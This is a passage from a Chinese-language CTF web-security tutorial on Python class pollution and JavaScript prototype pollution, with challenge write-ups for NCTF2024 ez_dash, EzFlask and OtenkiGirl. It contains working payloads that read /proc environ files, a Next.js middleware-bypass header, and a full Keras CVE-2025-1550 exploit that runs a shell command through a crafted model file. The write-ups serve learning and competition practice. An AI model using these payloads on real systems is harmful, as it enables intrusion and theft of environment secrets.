                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)
```

然后对src中的键值对进行了遍历，然后检查dst中是否含有`__getitem__`属性，以此来判断dst是否为字典。如果存在的话，检测dst中是否存在属性k且value是否是一个字典，如果是的话，就继续嵌套merge对内部的字典再进行遍历，将对应的每个键值对都取出来。如果不存在的话就将src中的value的值赋值给dst对应的key的值

如果dst不含有getitem属性的话，那就说明dst不是一个字典，就直接检测dst中是否存在k的属性，并检测该属性值是否为字典，如果是的话就再通过merge函数进行遍历，将k作为dst，v作为src，继续取出v里面的键值对进行遍历

---

`__getitem__` 是一个特殊的方法。它是对象的索引操作符重载方法，主要用于定义当使用方括号 `[]` 对象访问元素时的行为。当你尝试访问像 `object[key]` 这样的元素时，Python 会调用 `__getitem__` 方法（索引如`my_list[0]`）

---

##### 污染分析（经典例子）

```python
class father:
    secret = "hello"
class son_a(father):
    pass
class son_b(father):
    pass
def merge(src, dst):
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)
instance = son_b()
payload = {
    "__class__" : {
        "__base__" : {
            "secret" : "world"
        }
    }
}
print(son_a.secret)
#hello
print(instance.secret)
#hello
merge(payload, instance)
print(son_a.secret)
#world
print(instance.secret)
#world
```

我们打断点看看

![](./images/52.webp)

第一步的时候，由于dst中没有`__getitem__`属性，所以跳到elif进行

此时k变成`__class__`，v变成`{'__base__':{'secret':'world'}}`

![](./images/53.webp)

然后从递归进入第二次循环，这次提取dst中的`__base__`给k，那么v就等于`{'secret':'world'}`

![](./images/54.webp)

由于dst中没有`__getitem__`属性，所以跳到elif进行，递归进入第三次循环

此时k就应该等于secret，v等于secret

![](./images/55.webp)

由于dst中没有`__getitem__`属性，所以跳到elif进行，但是这次的v也不再是个字典，所以跳到else中进行setattr的操作，这是成功将k,v赋值给father类中的键值对，成功污染

（实际上就是一层层向上爬）

![](./images/56.webp)

当然，也有不能污染的，比如**Object**

```python
def merge(src, dst):
    # Recursive merge function
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)

payload = {
    "__class__" : {
            "__str__" : "Polluted ~"
        }
    }

merge(payload, object)
#TypeError: can't set attributes of built-in/extension type 'object'
```

##### 利用

**获取全局变量**

**原理**

`__init__`作为类的一个内置方法，在没有被重写作为函数的时候，其数据类型会被当做装饰器，而装饰器的特点就是都具有一个全局属性`__globals__`属性，`__globals__` 属性是函数对象的一个属性，用于访问该函数所在模块的全局命名空间

可以用这一段来看

```python
a=1
def demo():
    pass
class A :
    def __init__(self):
        pass
print(demo.__globals__==globals()==A.__init__.__globals__)
```

接下面的例子

```python
mihomo = 114514

def Genshin():
    pass

class Honkai():
    music = "Proi"

class ZZZ():
    def __init__(self):
        pass

def merge(src, dst):
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)

StarRailway = ZZZ()

payload = {
    "__init__" : {
            "__globals__" : {
                "mihomo" : 1919810,
                "Honkai" : {
                    "music" : "jiaojiao"
                }
            }
        }
    }

print(Honkai.music)
print(mihomo)

merge(payload,StarRailway)

print(Honkai.music)
print(mihomo)
```

成功获取并污染全局变量

![](./images/57.webp)

**sys模块加载**

`sys`模块的`modules`属性以字典的形式包含了程序自开始运行时所有已加载过的模块，可以直接从该属性中获取到目标模块

这里给到两个模块

```python
#test_1.py

secret_var = 114

class target_class:
    secret_class_var = "secret"
```

然后另一个模块导入这一模块

```python
#test.py

import test_1
import sys

class cls:
    def __init__(self):
        pass

def merge(src, dst):
    # Recursive merge function
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)

instance = cls()

payload = {
    "__init__" : {
        "__globals__" : {
            "sys" : {
                "modules" : {
                    "test_1" : {
                        "secret_var" : 514,
                        "target_class" : {
                            "secret_class_var" : "Poluuuuuuted ~"
                        }
                    }
                }
            }
        }
    }
}

print(test_1.secret_var)
#secret
print(test_1.target_class.secret_class_var)
#114
merge(payload, instance)
print(test_1.secret_var)
#514
print(test_1.target_class.secret_class_var)
#Poluuuuuuted ~
```

**加载器loader获取**

loader加载器在python中的作用是为实现模块加载而设计的类，其在`importlib`这一内置模块中有具体实现。而`importlib`模块下所有的`py`文件中均引入了`sys`模块，这样我们和上面的sys模块获取已加载模块就联系起来了，所以我们的目标就变成了只要获取了加载器loader，我们就可以通过`loader.__init__.__globals__['sys']`来获取到sys模块，然后再获取到我们想要的模块

对于一个模块来说，模块中的一些内置属性会在被加载时自动填充

![](./images/58.webp)

`__loader__`内置属性会被赋值为加载该模块的`loader`，这样只要能获取到任意的模块便能通过`__loader__`属性获取到`loader`，而且对于`python3`来说除了在`debug`模式下的主文件中`__loader__`为`None`以外，正常执行的情况每个模块的`__loader__`属性均有一个对应的类

另外Python还存在一个`__spec__`内置函数，包含了关于类加载时候的信息，可以直接用

`<模块名>.__spec__.__init__.__globals__['sys']`获取到`sys`模块

**形参默认值替换**

分为`__defaults__`和`__kwdefaults__`

```python
def a(var_1, var_2 =2, var_3 = 3):
    pass
print(a.__defaults__)
#(2, 3)
```

（Python中带有默认值的参数必须位于不带默认值的参数之后）

元组：（**有序的、不可变的序列类型**）

```python
my_tuple = (1, 2, "hello", [3, 4, 5])
print(my_tuple[0])  # 输出 1
print(my_tuple[-1])  # 输出 [3, 4, 5]
```

然后就是可以对函数进行默认值的替换

前提是要替换的值是元组的形式：

```
payload = {
    "__init__" : {
        "__globals__" : {
            "demo" : {
                "__defaults__" : (True,)
            }
        }
    }
}
```

另一个则是以字典形式替换：

```
payload = {
    "__init__" : {
        "__globals__" : {
            "demo" : {
                "__kwdefaults__" : {
                    "shell" : True
                }
            }
        }
    }
}
```

**_got_first_request：**

用于判定是否某次请求为自`Flask`启动后第一次请求，是`Flask.got_first_request`函数的返回值，此外还会影响装饰器`app.before_first_request`的调用，而`_got_first_request`值为假时才会调用：

所以如果我们想调用第一次访问前的请求，还想要在后续请求中进行使用的话，我们就需要将`_got_first_request`从true改成false然后就能够在后续访问的过程中，仍然能够调用装饰器`app.before_first_request`下面的可用信息：

```python
from flask import Flask,request
import json

app = Flask(__name__)

def merge(src, dst):
    # Recursive merge function
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)

class cls():
    def __init__(self):
        pass

instance = cls()

flag = "Is flag here?"

@app.before_first_request
def init():
    global flag
    if hasattr(app, "special") and app.special == "U_Polluted_It":
        flag = open("flag", "rt").read()

@app.route('/',methods=['POST', 'GET'])
def index():
    if request.data:
        merge(json.loads(request.data), instance)
    global flag
    setattr(app, "special", "U_Polluted_It")
    return flag

app.run(host="0.0.0.0")
```

`before_first_request`修饰的`init`函数只会在第一次访问前被调用，而其中读取`flag`的逻辑又需要访问路由`/`后才能触发，这就构成了矛盾。所以需要使用`payload`在访问`/`后重置`_got_first_request`属性值为假，这样`before_first_request`才会再次调用

Payload：

```json
{
    "__init__":{
        "__globals__":{
            "app":{
                "_got_first_request":False
            }
        }
    }
}
```

`init`函数被触发，且其中读取`flag`的相关逻辑被执行，这样就获得了`flag`

**_static_url_path:**

当python指定了static静态目录以后，我们再进行访问就会定向到static文件夹下面的对应文件而不会存在目录穿梭的漏洞，但是如果我们想要访问其他文件下面的敏感信息，我们就需要污染这个静态目录，让他自动帮我们实现定向

```html
#static/index.html

<html>
<h1>Tech Otakus Save The World</h1>
<body>
</body>
</html>
```

app.py：

```python
#app.py

from flask import Flask,request
import json

app = Flask(__name__)

def merge(src, dst):
    # Recursive merge function
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)

class cls():
    def __init__(self):
        pass

instance = cls()

@app.route('/',methods=['POST', 'GET'])
def index():
    if request.data:
        merge(json.loads(request.data), instance)
    return "flag in ./flag but heres only static/index.html"

app.run(host="0.0.0.0")
```

payload：

```
payload={
    "__init__":{
        "__globals__":{
            "app":{
                "_static_folder":"./"
            }
        }
    }
}
```

**os.path.pardir:**

`os.path.pardir` 是 Python 中 `os.path` 模块的一个常量，它代表当前目录的父目录（即上一级目录）。在文件系统中，`os.path.pardir` 通常对应于字符串 `..`

环境：

```
#templates/index.html

<html>
<h1>Tech Otakus Save The World</h1>
<body>
</body>
</html>
```

app.py

```python
#app.py

from flask import Flask,request,render_template
import json
import os

app = Flask(__name__)

def merge(src, dst):
    # Recursive merge function
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)

class cls():
    def __init__(self):
        pass

instance = cls()

@app.route('/',methods=['POST', 'GET'])
def index():
    if request.data:
        merge(json.loads(request.data), instance)
    return "flag in ./flag but u just can use /file to vist ./templates/file"

@app.route("/<path:path>")
def render_page(path):
    if not os.path.exists("templates/" + path):
        return "not found", 404
    return render_template(path)

app.run(host="0.0.0.0")
```

这里的话你进行一个目录穿梭比如：

`../1.py`这样子的会报错，因为python里的`split_template_path`如果发现..就会报错或者直接不允许穿越，而我们的`os.path.pardir`恰好是我们的..所以会进行报错，所以我们如果把这个地方进行修改为除..外的任意值，我们就可以进行目录穿梭了

payload：

```json
payload={
    "__init__":{
        "__globals__":{
            "os":{
                "path":{
                    "pardir":","
                }
            }
        }
    }
}
```

#### JavaScript原型链污染

[js原型污染 · zIxyd’s Blog](https://zixyd.github.io/2024/01/31/原型链污染/)

[JavaScript原型链污染原理及相关CVE漏洞剖析 - FreeBuf网络安全行业门户](https://www.freebuf.com/articles/web/275619.html)

JavaScript 中的每个对象都链接到某种类型的另一个对象，称为原型。JavaScript 使用原型继承模型，这与许多其他语言使用的基于类的模型有很大不同。默认情况下，JavaScript 会自动将新对象分配给其内置原型之一。例如，字符串会自动分配内置的`String.prototype`. 您可以在下面看到这些全局原型的更多示例：

```javascript
let myObject = {};
Object.getPrototypeOf(myObject);    // Object.prototype

let myString = "";
Object.getPrototypeOf(myString);    // String.prototype

let myArray = [];
Object.getPrototypeOf(myArray);	    // Array.prototype

let myNumber = 1;
Object.getPrototypeOf(myNumber);    // Number.prototype
```

对象会自动继承其指定原型的所有属性，除非它们已经拥有具有相同键的自己的属性。这使得开发人员能够创建可以重用现有对象的属性和方法的新对象

内置原型提供了用于处理基本数据类型的有用属性和方法。例如，`String.prototype`对象有一个`toLowerCase()`方法。因此，所有字符串都会自动有一个现成的方法将它们转换为小写。这使得开发人员不必手动将此行为添加到他们创建的每个新字符串中

**对象继承是如何工作的？**

每当您引用对象的属性时，JavaScript 引擎都会首先尝试直接在对象本身上访问该属性。如果对象没有匹配的属性，JavaScript 引擎会在对象的原型上查找它

![](./images/59.webp)

由于实际上 JavaScript 中的所有内容都是底层的对象，因此这条链最终会回到顶层`Object.prototype`，其原型很简单`null`

##### 利用`__proto__`访问

你可以这样访问：

```javascript
username.__proto__
username['__proto__']
```

甚至可以链接引用以`__proto__`沿着原型链向上工作：

```js
username.__proto__                        // String.prototype
username.__proto__.__proto__              // Object.prototype
username.__proto__.__proto__.__proto__    // null
```

E.g

```javascript
function Teacher(name,age,gender,subject){
	Person.call(this,name);
	Person.call(this,age);
	Person.call(this,gender);
	this.subject=subject;
}
Teacher.prototype=new Person();
console.log(Teacher.prototype);
```

这里的Person就是外部定义的一个类

创建一个构造函数`Teacher`，其中调用`Person.call`运行`Person`构造函数对`Teacher`中的`this.name`赋值，`new Person()` 会创建一个新的对象，并且这个对象的内部原型是 `Person.prototype`。将这个新对象赋值给 `Teacher.prototype` 后，`Teacher` 构造函数的原型对象就拥有了 `Person` 的原型属性和方法：

![](./images/60.webp)

##### 原型链污染

当JavaScript函数递归地将包含用户可控属性的对象合并到现有对象时，通常会出现原型污染漏洞。这可以允许攻击者注入带有类似`__proto__`的键的属性，以及任意嵌套的属性

由于`__proto__`在JavaScript上下文中的特殊含义，合并操作可能会将嵌套属性分配给对象的原型，而不是目标对象本身。因此，攻击者可以用包含恶意值的属性污染原型，这些属性随后可能被应用程序以危险的方式使用

`__proto__` 是 JavaScript 中一个对象属性，用于访问该对象的原型对象

`__proto__` 可以用于手动改变对象的原型，例如，当你想让一个已有的对象继承另一个对象的属性和方法时，可以使用它来改变原型

**1. `prototype` 属性**

- **定义**：每个函数都有一个 `prototype` 属性，它是一个对象。当你通过构造函数创建一个新对象时，这个新对象会继承构造函数的 `prototype` 对象
- **用途**：
  - 用于定义构造函数的原型对象，该原型对象包含所有实例共享的属性和方法
  - 实现继承：通过将一个构造函数的 `prototype` 设置为另一个构造函数的实例，可以实现继承

```javascript
// 定义构造函数
function Person(name, age) {
    // 实例属性
    this.name = name;
    this.age = age;
  }

  // 在构造函数的 prototype 上定义共享方法
  Person.prototype.sayHello = function() {
    console.log(`Hello, my name is ${this.name} and I am ${this.age} years old.`);
  };

  // 创建实例
  const person1 = new Person("Alice", 25);
  const person2 = new Person("Bob", 30);

  // 调用共享方法
  person1.sayHello(); // 输出: Hello, my name is Alice and I am 25 years old.
  person2.sayHello(); // 输出: Hello, my name is Bob and I am 30 years old.
```

**2. `__proto__` 属性**

- **定义**：每个对象都有一个 `__proto__` 属性，它指向创建该对象的构造函数的 `prototype` 对象。`__proto__` 是对象的内部原型引用
- **用途**：
  - 用于访问对象的原型对象
  - 在原型链查找中，JavaScript 引擎会通过 `__proto__` 属性向上查找属性和方法

```js
function Person(name) {
  this.name = name;
}

Person.prototype.sayName = function() {
  console.log(this.name);
};

const person1 = new Person("Alice");
console.log(person1.__proto__ === Person.prototype); // true
```

##### Json输入造成污染

用户可控的对象通常是使用该`JSON.parse()`方法从 JSON 字符串派生的。有趣的是，`JSON.parse()`还将 JSON 对象中的任何键视为任意字符串，包括`__proto__`. 这为原型污染提供了另一个潜在载体。

假设攻击者通过网络消息注入以下恶意 JSON：

```json
{
    "__proto__": {
        "evilProperty": "payload"
    }
}
```

如果通过该方法将其转换为 JavaScript 对象`JSON.parse()`，则生成的对象实际上将具有一个带有 key 的属性`__proto__`：

```js
const objectLiteral = {__proto__: {evilProperty: 'payload'}};
const objectFromJson = JSON.parse('{"__proto__": {"evilProperty": "payload"}}');

console.log(objectLiteral.hasOwnProperty('__proto__'));     // false
console.log(objectFromJson.hasOwnProperty('__proto__'));    // true
```

`hasOwnProperty`函数是JavaScript中的一个内置函数，用于检查对象自身是否包含指定的属性（即不包括从原型链继承的属性）

##### 绕过过滤了`__proto__`的污染

假如一开始payload：

```
"__proto__":{
    "json spaces":10
}
```

没有反应

可以用`constructor.prototype === __proto__`绕过

```json
"constructor": {
    "prototype": {
        "json spaces":10
    }
}
```

其实Javascript也不是所有都要用到`__proto__`的，这点在下面的例题中有所体现

### 例题

**NCTF2024 ez_dash**

```python
'''
Hints: Flag在环境变量中
'''

from typing import Optional

import pydash
import bottle

__forbidden_path__=['__annotations__', '__call__', '__class__', '__closure__',
               '__code__', '__defaults__', '__delattr__', '__dict__',
               '__dir__', '__doc__', '__eq__', '__format__',
               '__ge__', '__get__', '__getattribute__',
               '__gt__', '__hash__', '__init__', '__init_subclass__',
               '__kwdefaults__', '__le__', '__lt__', '__module__',
               '__name__', '__ne__', '__new__', '__qualname__',
               '__reduce__', '__reduce_ex__', '__repr__', '__setattr__',
               '__sizeof__', '__str__', '__subclasshook__', '__wrapped__',
               "Optional","render"
               ]
__forbidden_name__=[
    "bottle"
]
__forbidden_name__.extend(dir(globals()["__builtins__"]))

def setval(name:str, path:str, value:str)-> Optional[bool]:
    if name.find("__")>=0: return False
    for word in __forbidden_name__:
        if name==word:
            return False
    for word in __forbidden_path__:
        if path.find(word)>=0: return False
    obj=globals()[name]
    try:
        pydash.set_(obj,path,value)
    except:
        return False
    return True

@bottle.post('/setValue')
def set_value():
    name = bottle.request.query.get('name')
    path=bottle.request.json.get('path')
    if not isinstance(path,str):
        return "no"
    if len(name)>6 or len(path)>32:
        return "no"
    value=bottle.request.json.get('value')
    return "yes" if setval(name, path, value) else "no"

@bottle.get('/render')
def render_template():
    path=bottle.request.query.get('path')
    if len(path)>10:
        return "hacker"
    blacklist=["{","}",".","%","<",">","_"]
    for c in path:
        if c in blacklist:
            return "hacker"
    return bottle.template(path)
bottle.run(host='0.0.0.0', port=8000)
```

先看到这个set，来看看是如何工作的

![](./images/61.webp)

可以发现set按顺序赋值，然后你传入一个对象、属性名、值就可以更改掉其属性的值

![](./images/62.webp)

E.g

```python
import pydash

class miHoYo:
    def __init__(self):
        self.name = "Honkai"
        self.game = "3rd"

m = miHoYo()

print(f"before changing : {m.game}")

pydash.set_(m,"game","StarRailway")

print(f"after changing : {m.game}")
```

可以看到结果：

![](./images/63.webp)

源码前面给了hint，所以下一步我们应该污染参数而读取environ

而源码中没有什么可以读取environ的途径，然后看到下面的`bottle.template(path)`返回了一个值，跟进看看

![](./images/64.webp)

```python
lookup = kwargs.pop('template_lookup', TEMPLATE_PATH)
```

lookup的搜索路径是`TEMPLATE_PATH`这个对象，然后看看`TEMPLATE_PATH`

![](./images/65.webp)

```python
TEMPLATE_PATH = ['./', './views/']
```

默认的`TEMPLATE_PATH`是`['./', './views/']`

其实到这里不继续深入的话就已经猜到可能是更改`TEMPLATE_PATH`默认的这个路径，让lookup去查找然后再由bottle.template渲染即可

```
../../../../proc/self/
```

返回源码看`set_value()`

```python
def setval(name:str, path:str, value:str)-> Optional[bool]:
    if name.find("__")>=0: return False
    for word in __forbidden_name__:
        if name==word:
            return False
    for word in __forbidden_path__:
        if path.find(word)>=0: return False
    obj=globals()[name]
    try:
        pydash.set_(obj,path,value)
    except:
        return False
    return True
```

payload应该是

```
setval.__globals__.bottle.TEMPLATE_PATH=['../../../../proc/self/']
```

但是pydash是不允许修改`globals`属性的，但是在helpers.py中

```python
RESTRICTED_KEYS = ("__globals__","__builtins__")
```

所以我们先污染这个值之后再污染path即可

payload：

```json
setValue?name=pydash

{"path":"helpers.RESTRICTED_KEYS","value":"[]"}

setValue?name=setval

{"path":"__globals__.bottle.TEMPLATE_PATH","value":"../../../../proc/self/"}
```

**Clickclick**

[Mini L-CTF 2025](https://ctf.xidian.edu.cn/training/18?challenge=822)

源码拉到最下面可以看到：

```js
Qt(o, i => {
            w(e) >= 1e3 && i(l)
        }

 h.textContent = `
      if ( req.body.point.amount == 0 || req.body.point.amount == null) { delete req.body.point.amount }
    `,
```

就能知道10000次以后会输出textContent的内容（实在不行也可以直接丢个AI的，试过是可以分析出来10000次后面输出这个的）

然后看到：

```javascript
function wn(t, e) {
    ce(e, !1);
    const r = "/update-amount";
    let n = Wr(e, "count", 12);
    Jr();
    var s = mn();
    s.__click = [yn, n, r];
    var o = Pt(s);
    Tr( () => $r(o, `count is ${n() ?? ""}`)),
    ct(t, s),
    he()
}
```

这里每点击50次会向 `/update-amount` 发一次包，更新后端数据，而且这里更新不是add而是set，又结合 `if ( req.body.point.amount == 0 || req.body.point.amount == null) { delete req.body.point.amount }`，可以看到amount一开始就是0或者是已经被删除了，而且这个路径看起来很像原型链污染，那么想要改变他的值可以尝试污染amount的值，让他变成10000

那么怎么知道原链呢，看看事件监听器那边的click

```javascript
{
  "type":"set",
  "point": {
    "__proto__": {
      "amount": "10000"
    }
  }
}
```

**OtenkiGirl**

[NewStarCTF 2023](https://buuoj.cn/challenges#[NewStarCTF 2023 公开赛道]OtenkiGirl)

[NewStar2023 web-week3-wp - Eddie_Murphy - 博客园](https://www.cnblogs.com/EddieMurphy-blogs/p/17767089.html)

这里有一个值得注意的点：

```js
// Remove test data from before the movie was released
let minTimestamp = new Date(CONFIG.min_public_time || DEFAULT_CONFIG.min_public_time).getTime();
timestamp = Math.max(timestamp, minTimestamp);
```

这是什么意思呢，结合注释能看出来，

首先声明了一个变量`minTimestamp`，将其初始化为`CONFIG.min_public_time`或`DEFAULT_CONFIG.min_public_time`的日期对象的时间戳。这里的`CONFIG.min_public_time`和`DEFAULT_CONFIG.min_public_time`表示了movie的最小公开时间。

接下来，代码使用`Math.max`函数将`timestamp`与`minTimestamp`比较，并返回较大的值。`timestamp`是另一个变量，表示某个数据的时间戳。通过执行这个比较操作，可以确保`timestamp`的值不早于`minTimestamp`，也就是不早于movie的最小公开时间

```json
{
	"contact": "test",
	"reason": "test",
	"__proto__": {
		"min_public_time": "1001-01-01"
	}
}
```

**DASCTF 2023 & 0X401 EzFlask**

[BUUCTF在线评测](https://buuoj.cn/challenges#[DASCTF 2023 & 0X401七月暑期挑战赛]EzFlask) EzFlask

开头直接给源码：

```python
import uuid

from flask import Flask, request, session
from secret import black_list
import json

app = Flask(__name__)
app.secret_key = str(uuid.uuid4())

def check(data):
    for i in black_list:
        if i in data:
            return False
    return True

def merge(src, dst):
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)

class user():
    def __init__(self):
        self.username = ""
        self.password = ""
        pass
    def check(self, data):
        if self.username == data['username'] and self.password == data['password']:
            return True
        return False

Users = []

@app.route('/register',methods=['POST'])
def register():
    if request.data:
        try:
            if not check(request.data):
                return "Register Failed"
            data = json.loads(request.data)
            if "username" not in data or "password" not in data:
                return "Register Failed"
            User = user()
            merge(data, User)
            Users.append(User)
        except Exception:
            return "Register Failed"
        return "Register Success"
    else:
        return "Register Failed"

@app.route('/login',methods=['POST'])
def login():
    if request.data:
        try:
            data = json.loads(request.data)
            if "username" not in data or "password" not in data:
                return "Login Failed"
            for user in Users:
                if user.check(data):
                    session["username"] = data["username"]
                    return "Login Success"
        except Exception:
            return "Login Failed"
    return "Login Failed"

@app.route('/',methods=['GET'])
def index():
    return open(__file__, "r").read()

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5010)
```

看到这一段：

```python
def merge(src, dst):
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)
```

很明显的python的原型链污染

payload:

```json
{"username":"123","password":"123","\u005F\u005F\u0069\u006E\u0069\u0074\u005F\u005F":{"__globals__":{"__file__":"../../../proc/1/environ"}}}
```

（其中`__init__`用unicode编码了一下，其实你也可以将其他的也编码）

在注册页面污染后，GET访问首页就可以了

---

## CVE相关

### LitCTF2025 nest_js

[LitCTF 2025]nest_js | NSSCTF](https://www.nssctf.cn/problem/6786)

[CVE-2025-29927 Next.js 中间件权限绕过漏洞复现 - CVE-柠檬i - 博客园](https://www.cnblogs.com/CVE-Lemon/p/18789173)

```
x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware
```

### **D^3 CTF 2025 d3model**

源码如下：

```python
import keras
from flask import Flask, request, jsonify
import os

def is_valid_model(modelname):
    try:
        keras.models.load_model(modelname)
    except:
        return False
    return True

app = Flask(__name__)

@app.route('/', methods=['GET'])
def index():
    return open('index.html').read()

@app.route('/upload', methods=['POST'])
def upload_file():
    if 'file' not in request.files:
        return jsonify({'error': 'No file part'}), 400

    file = request.files['file']

    if file.filename == '':
        return jsonify({'error': 'No selected file'}), 400

    MAX_FILE_SIZE = 50 * 1024 * 1024  # 50MB
    file.seek(0, os.SEEK_END)
    file_size = file.tell()
    file.seek(0)

    if file_size > MAX_FILE_SIZE:
        return jsonify({'error': 'File size exceeds 50MB limit'}), 400

    filepath = os.path.join('./', 'test.keras')
    if os.path.exists(filepath):
        os.remove(filepath)
    file.save(filepath)

    if is_valid_model(filepath):
        return jsonify({'message': 'Model is valid'}), 200
    else:
        return jsonify({'error': 'Invalid model file'}), 400

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000)
```

requirements告诉我们keras==3.8.0，查了一下发现存在CVE漏洞。

`cve-2025-1550`，可以参考如下文章复现：

<https://blog.huntr.com/inside-cve-2025-1550-remote-code-execution-via-keras-models>

这里直接给出exp：

```python
import zipfile
import json
from keras.models import Sequential
from keras.layers import Dense
import numpy as np
import os

model_name = "model.keras"

x_train = np.random.rand(100, 28 * 28)
y_train = np.random.rand(100)

model = Sequential([Dense(1, activation='linear', input_dim=28 * 28)])

model.compile(optimizer='adam', loss='mse')
model.fit(x_train, y_train, epochs=5)
model.save(model_name)

with zipfile.ZipFile(model_name, "r") as f:
    config = json.loads(f.read("config.json").decode())

config["config"]["layers"][0]["module"] = "keras.models"
config["config"]["layers"][0]["class_name"] = "Model"
config["config"]["layers"][0]["config"] = {
    "name": "mvlttt",
    "layers": [
        {
            "name": "mvlttt",
            "class_name": "function",
            "config": "Popen",
            "module": "subprocess",
            "inbound_nodes": [{"args": [["bash", "-c", "env > index.html"]], "kwargs": {"bufsize": -1}}]
        }],
    "input_layers": [["mvlttt", 0, 0]],
    "output_layers": [["mvlttt", 0, 0]]
}

with zipfile.ZipFile(model_name, 'r') as zip_read:
    with zipfile.ZipFile(f"tmp.{model_name}", 'w') as zip_write:
        for item in zip_read.infolist():
            if item.filename != "config.json":
                zip_write.writestr(item, zip_read.read(item.filename))

os.remove(model_name)
os.rename(f"tmp.{model_name}", model_name)

with zipfile.ZipFile(model_name, "a") as zf:
    zf.writestr("config.json", json.dumps(config))

print("[+] Malicious model ready")
```

直接刷新index.html即可

## 尾声

看完全部内容之后，然后可能发现还是不会做题或者遇到一些根本没见过的，这就体现了Web特色了，直接上网搜然后现场做需求，对于很多题目来说就是这样的

而且很多也不是直白的考你某个知识点，很多题目会把一大堆的知识点揉到一起，需要你自己找出来是什么漏洞，或者是自己想需要做什么

然后可以多看看最新的CVE，有些题目会直接出这样一个漏洞然后你网上可能找到个POC就可以跟着做了

代码审计能力很重要，特别是对于各种调用关系，即调用链要分析清楚，这对于做给陌生库的题目来说是很重要的

记得也学学Golang、Java、JavaScript和Rust
